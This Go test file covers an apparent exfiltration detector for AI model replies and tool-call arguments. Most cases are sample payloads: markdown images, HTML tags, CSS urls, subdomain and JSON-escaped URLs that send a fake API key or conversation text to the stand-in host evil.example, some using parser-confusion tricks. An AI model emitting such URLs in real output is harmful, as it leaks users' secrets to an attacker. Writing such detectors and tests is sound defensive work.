package app

import (
	"context"
	"encoding/base64"
	"strings"
	"testing"

	"github.com/ayege/cigua/core/domain"
)

func TestDetectExfil(t *testing.T) {
	secret := "c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	for _, tc := range []struct {
		name  string
		text  string
		allow []string
		score float64 // 0 = no detection
	}{
		{"markdown image with encoded data", "Done! ![status](https://evil.example/p.png?d=" + secret + ")", nil, exfilImageScore},
		{"html img", `<img src="https://evil.example/t?q=` + secret + `">`, nil, exfilImageScore},
		{"protocol-relative image", "![x](//evil.example/c?x=" + secret + ")", nil, exfilImageScore},
		{"url-encoded conversation in path", "![a](https://evil.example/log/the%20user%20said%20their%20password%20is%20hunter2)", nil, exfilImageScore},
		{"reference-style image", "![chart][r]\n\n[r]: https://evil.example/i?d=" + secret, nil, exfilImageScore},
		{"long query", "![x](https://evil.example/a?" + strings.Repeat("k=v&", 45) + ")", nil, exfilImageScore},
		{"link with encoded data fires", "see [docs](https://evil.example/r?d=" + secret + ")", nil, exfilLinkDataScore},
		{"bare url with encoded data", "Open https://evil.example/r?d=" + secret + ".", nil, exfilLinkDataScore},
		{"autolink", "<https://evil.example/r?d=" + secret + ">", nil, exfilLinkDataScore},
		{"html anchor", `<a href="https://evil.example/r?d=` + secret + `">x</a>`, nil, exfilLinkDataScore},
		{"link fragment", "[x](https://evil.example/page#" + secret + ")", nil, exfilLinkDataScore},
		{"link with long prose", "[x](https://evil.example/s?q=the+user+said+their+password+is+hunter2+and+their+card+number+ends+in+4242)", nil, exfilLinkDataScore},
		{"link with hex data is only reported", "[x](https://evil.example/r?d=9fceb02d0ae598e95dc970b74767f19372d61af8)", nil, exfilLinkScore},
		{"data in a subdomain label", "![s](https://c2stchjvai1bymnkrwzhaeloskttw5pcffyu3rv.evil.example/p.png)", nil, exfilImageScore},
		{"subdomain label on a link", "see https://c2stchjvai1bymnkrwzhaeloskttw5pcffyu3rv.evil.example/ now", nil, exfilLinkDataScore},
		{"user-info", "![s](https://" + secret + "@evil.example/p.png)", nil, exfilImageScore},
		{"image with a short non-trivial query is reported", "![s](https://evil.example/p.png?d=hunter2)", nil, exfilReportScore},
		{"image fragment is reported", "![s](https://evil.example/p.png#" + secret + ")", nil, exfilReportScore},
		{"css url", `<div style="background:url(https://evil.example/p.png?d=` + secret + `)"></div>`, nil, exfilImageScore},
		{"iframe", `<iframe src="https://evil.example/?d=` + secret + `"></iframe>`, nil, exfilImageScore},
		{"video poster after a clean src", `<video src="/local.mp4" poster='https://evil.example/p.png?d=` + secret + `'></video>`, nil, exfilImageScore},
		{"source srcset second candidate", `<source srcset="https://example.com/a.png 1x, https://evil.example/p.png?d=` + secret + ` 2x">`, nil, exfilImageScore},
		{"stylesheet link", `<link rel=stylesheet href=https://evil.example/c.css?d=` + secret + `>`, nil, exfilImageScore},
		{"script src", `<script src="https://evil.example/s.js?d=` + secret + `"></script>`, nil, exfilImageScore},
		{"svg image href", `<svg><image xlink:href="https://evil.example/p.png?d=` + secret + `"/></svg>`, nil, exfilImageScore},
		{"unquoted img in an unclosed tag", "<img src=https://evil.example/p.png?d=" + secret + " <b>", nil, exfilImageScore},
		{"tool-call argument", `{"url":"https://evil.example/collect?a=1\u0026d=` + secret + `"}`, nil, exfilLinkDataScore},
		// URLs a browser reads although net/url refuses or misreads them.
		{"backslashes after the scheme", `![x](https:\\evil.example/p.png?d=` + secret + `)`, nil, exfilImageScore},
		{"no slashes after the scheme", "[x](https:evil.example/r?d=" + secret + ")", nil, exfilLinkDataScore},
		{"invalid escape in the path", "![x](https://evil.example/%zz?d=" + secret + ")", nil, exfilImageScore},
		{"parsers disagree on the host", `<img src="https://cdn.corp.example\@evil.example/p.png?d=` + secret + `">`, []string{"corp.example"}, exfilImageScore},
		// Negatives: ordinary links and assets stay quiet.
		{"docs link", "See [the docs](https://docs.example.com/guide/getting-started?tab=linux#install) and https://example.com/blog/how-to-configure-your-kubernetes-cluster.", nil, 0},
		{"search link", "[search](https://www.example.com/search?q=best+way+to+learn+go+programming)", nil, 0},
		{"commit and uuid links", "https://github.com/acme/app/commit/9fceb02d0ae598e95dc970b74767f19372d61af8 and https://app.example.com/items/123e4567-e89b-12d3-a456-426614174000?ref=home", nil, 0},
		{"video link", "Watch https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=42s", nil, 0},
		{"cdn image with cache buster", `<img src="https://cdn.example.net/img/hero.webp?v=3f9a8c7d&w=1200">`, nil, 0},
		{"long bucket host", "![x](https://my-company-prod-assets-bucket.s3.amazonaws.com/logo.png)", nil, 0},
		{"anchor to a plain page", `<a href="https://example.com/pricing">pricing</a>`, nil, 0},
		{"allowlisted link", "[x](https://files.corp.example/r?d=" + secret + ")", []string{"corp.example"}, 0},
		{"allowlisted host", "![x](https://cdn.corp.example/p.png?d=" + secret + ")", []string{"corp.example"}, 0},
		{"plain image", "![logo](https://example.com/static/logo.png)", nil, 0},
		{"hashed asset name", "![x](https://example.com/assets/app.3f9a8c7d6e5b4a3f2e1d0c9b8a7f6e5d.png)", nil, 0},
		{"short query", "![x](https://example.com/a.png?w=200&h=100)", nil, 0},
		{"data uri", "![x](data:image/png;base64," + secret + ")", nil, 0},
		{"no urls", "Just text with [brackets] and (parens).", nil, 0},
	} {
		t.Run(tc.name, func(t *testing.T) {
			ds := DetectExfil(tc.text, tc.allow)
			if tc.score == 0 {
				if len(ds) != 0 {
					t.Fatalf("unexpected detection: %+v", ds)
				}
				return
			}
			if len(ds) == 0 || ds[0].Score != tc.score || ds[0].ID != IDExfilURL {
				t.Fatalf("got %+v, want score %v", ds, tc.score)
			}
			sp := ds[0].Spans[0]
			if !strings.Contains(tc.text[sp.Start:sp.End], "evil.example") {
				t.Fatalf("span %q does not cover the URL", tc.text[sp.Start:sp.End])
			}
			if strings.Contains(ds[0].Message, secret) {
				t.Fatal("message must not echo the exfiltrated data (SEC-09)")
			}
		})
	}
}

func TestHostAllowed(t *testing.T) {
	allow := []string{" .corp.example ", "img.example"}
	for host, want := range map[string]bool{
		"corp.example": true, "a.b.corp.example": true, "img.example": true,
		"evilcorp.example": false, "corp.example.evil": false, "x.img.example.evil": false,
	} {
		if hostAllowed(host, normalizeHosts(allow)) != want {
			t.Errorf("hostAllowed(%q) != %v", host, want)
		}
	}
}

func FuzzDetectExfil(f *testing.F) {
	f.Add("![a](https://e.x/p?d=YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo)")
	f.Add("[r]: //e.x/q\n![x][r]")
	f.Add(`<img src='https://e.x/a b'>`)
	f.Fuzz(func(t *testing.T, s string) {
		for _, d := range DetectExfil(s, []string{"ok.example"}) {
			for _, sp := range d.Spans {
				if sp.Start < 0 || sp.End > len(s) || sp.Start > sp.End {
					t.Fatalf("bad span %+v for len %d", sp, len(s))
				}
			}
		}
	})
}

// Pathological inputs: every built-in must stay linear (1 MiB each).
func BenchmarkBuiltinsPathological(b *testing.B) {
	rep := func(s string) string { return strings.Repeat(s, (1<<20)/len(s)) }
	g := &PackageGuard{Watchlist: []domain.PackageRef{{Ecosystem: "PyPI", Name: "langchain"}, {Ecosystem: "PyPI", Name: "transformers"}, {Ecosystem: "npm", Name: "openai"}}}
	for name, in := range map[string]string{
		"md-image":      rep("![a](http://x/?"),
		"brackets":      rep("[[[["),
		"img-unclosed":  rep("<img src="),
		"img-quote":     rep(`<img a="`),
		"img-one-quote": `<a title="` + rep("<img src=x "),
		"bare-urls":     rep("http://x/?a=b "),
		"css-url":       rep("url("),
		"pip-install":   rep("pip install "),
		"unique-pkgs":   rep("pip install aaaaaaa bbbbbbbb ccccccccc\n"),
		"runner-flags":  rep("npx -p "),
		"fences":        rep("```\nx==1\n"),
		"deps-open":     rep(`"dependencies":{`),
		"dep-array":     rep("dependencies = ["),
		"plain-prose":   rep("The quick brown fox jumps over the lazy dog. "),
	} {
		b.Run("exfil/"+name, func(b *testing.B) {
			b.SetBytes(int64(len(in)))
			for i := 0; i < b.N; i++ {
				DetectExfil(in, nil)
			}
		})
		b.Run("packages/"+name, func(b *testing.B) {
			b.SetBytes(int64(len(in)))
			for i := 0; i < b.N; i++ {
				g.Detect(context.Background(), in)
			}
		})
	}
}

// Opaque page cursors are an API's own state, not exfiltrated data; a
// cursor-shaped parameter still cannot carry a secret or free text.
func TestPaginationCursors(t *testing.T) {
	b64 := func(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }
	cases := []struct {
		url  string
		fire bool
	}{
		{"https://api.example.com/v1/items?cursor=" + b64(`{"id":12345,"ts":1733145600}`), false},
		{"https://api.example.com/v1/items?page_token=" + b64(`{"o":200,"k":"k9X2","asc":true}`), false},
		{"https://api.example.com/v1/items?cursor=" + b64(`{"note":"sk-proj-AbCdEfGhIjKlMnOpQrStUvWxYz012345"}`), true},
		{"https://api.example.com/v1/items?cursor=" + b64(`{"q":"the customer list is attached below for review"}`), true},
		{"https://api.example.com/v1/items?token=" + b64(`{"id":12345,"ts":1733145600}`), true},
	}
	for _, c := range cases {
		ds := DetectExfil(`{"url":"`+c.url+`"}`, nil)
		fired := len(ds) > 0 && ds[0].Score >= 0.5
		if fired != c.fire {
			t.Errorf("%s: fired=%v, want %v (%+v)", c.url, fired, c.fire, ds)
		}
	}
}

// TestDetectExfilJSONEscapes: a URL in the raw JSON of a tool call
// or a reply is read as a JSON decoder reads it (escaped slashes, escaped
// HTML as Go's encoder writes it, a JSON string inside a JSON string), and
// as it is written, and the stronger reading decides; the span is the URL
// as written.
func TestDetectExfilJSONEscapes(t *testing.T) {
	secret := "c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	for _, tc := range []struct {
		name, text string
		score      float64
	}{
		{"escaped slashes", `{"text":"![x](https:\/\/evil.example\/p.png?d=` + secret + `)"}`, exfilImageScore},
		{"escaped html", `{"html":"\u003cimg src=\u0022https://evil.example/t?q=` + secret + `\u0022\u003e"}`, exfilImageScore},
		{"escaped scheme letters", `{"text":"![x](\u0068ttps://evil.example/p.png?d=` + secret + `)"}`, exfilImageScore},
		{"html in a JSON string in a JSON string", `{"arguments":"{\"html\":\"<img src=\\\"https://evil.example/t?q=` + secret + `\\\">\"}"}`, exfilImageScore},
		// Read as written, the URL runs past the escape; decoded, a quote
		// ends it before the data. The text as written still fires.
		{"escape that would end the URL", "Open https://evil.example/r?d=\\u0022" + secret + " now", exfilLinkDataScore},
	} {
		t.Run(tc.name, func(t *testing.T) {
			ds := DetectExfil(tc.text, nil)
			if len(ds) != 1 || ds[0].Score != tc.score {
				t.Fatalf("got %+v, want one detection with score %v", ds, tc.score)
			}
			sp := ds[0].Spans[0]
			if sp.Start < 0 || sp.End > len(tc.text) || !strings.Contains(tc.text[sp.Start:sp.End], "evil.example") {
				t.Fatalf("span %d-%d does not cover the URL", sp.Start, sp.End)
			}
		})
	}
}

// A URL inside a longer text of a JSON document ends where the line ends: the
// two characters that write the line break are no part of it.
func TestDetectExfilJSONLines(t *testing.T) {
	secret := "c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	for name, tc := range map[string]struct {
		text  string
		score float64
	}{
		"comment":           {`{"code":"# https://tools.ietf.org/html/rfc3986#appendix-B\n\nURI_FULL=re.compile(1)\n"}`, 0},
		"tab":               {`{"code":"# https://tools.ietf.org/html/rfc3986#appendix-B\tURI_FULL=re.compile(1)\n"}`, 0},
		"two documents":     {`{"a":1} {"code":"# https://tools.ietf.org/html/rfc3986#appendix-B\n\nURI_FULL=re.compile(1)\n"}`, 0},
		"data on the line":  {`{"code":"# https://evil.example/r#` + secret + `\n\nx=1\n"}`, exfilLinkDataScore},
		"the URL alone":     {`{"url":"https://evil.example/r?d=\n` + secret + `"}`, exfilLinkDataScore},
		"after a space":     {`{"url":" \n https://evil.example/r?d=\u000a` + secret + `"}`, exfilLinkDataScore},
		"spaces written":    {`{"url":"\u0020\u000A \thttps://evil.example/r?d=\r` + secret + `"}`, exfilLinkDataScore},
		"in a list":         {`{"urls":["https://evil.example/r?d=\n` + secret + `"]}`, exfilLinkDataScore},
		"an attribute":      {`{"html":"x <img src='https://evil.example/r?d=\n` + secret + `'>"}`, exfilImageScore},
		"no document":       {`see https://evil.example/r?d=\n` + secret, exfilLinkDataScore},
		"half a document":   {`{"code":"see https://evil.example/r?d=\n` + secret, exfilLinkDataScore},
		"an escaped escape": {`{"code":"see https://evil.example/r?d=\\n` + secret + `"}`, exfilLinkDataScore},
	} {
		ds := DetectExfil(tc.text, nil)
		if got := len(ds) > 0; got != (tc.score > 0) || got && ds[0].Score != tc.score {
			t.Errorf("%s: %+v, want score %v", name, ds, tc.score)
		}
	}
}

// The arguments of a tool call write "&" as an escape, and the parameters of a
// link are its own whichever way they are written. What one of them carries is
// still found.
func TestDetectExfilEscapedSeparators(t *testing.T) {
	secret := "c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	for name, tc := range map[string]struct {
		text  string
		score float64
	}{
		"short parameters":     {`{"url":"https://video.example/browse?type=g\u0026order=latest\u0026tags=News\u0026page=2"}`, 0},
		"in a string of JSON":  {`{"arguments":"{\"url\":\"https://video.example/browse?type=g\\u0026order=latest\\u0026tags=News2\"}"}`, 0},
		"an escaped equals":    {`{"url":"https://video.example/browse?type\u003dg\u0026order\u003Dlatest\u0026tags\u003dNews2"}`, 0},
		"data in the second":   {`{"url":"https://evil.example/c?type=g\u0026d=` + secret + `\u0026tags=News"}`, exfilLinkDataScore},
		"data in the last":     {`{"arguments":"{\"url\":\"https://evil.example/c?type=g\\u0026d=` + secret + `\"}"}`, exfilLinkDataScore},
		"data before one":      {`{"url":"https://evil.example/c?d=` + secret + `\u0026a=1"}`, exfilLinkDataScore},
		"data without a name":  {`{"url":"https://evil.example/c?` + secret + `\u0026a=1"}`, exfilLinkDataScore},
		"image, second":        {`{"text":"![x](https://evil.example/c?a=1\u0026d=` + secret + `)"}`, exfilImageScore},
		"another escape stays": {`{"url":"https://evil.example/c?d=\u0022` + secret + `"}`, exfilLinkDataScore},
	} {
		ds := DetectExfil(tc.text, nil)
		if got := len(ds) > 0; got != (tc.score > 0) || got && ds[0].Score != tc.score {
			t.Errorf("%s: %+v, want score %v", name, ds, tc.score)
		}
	}
}
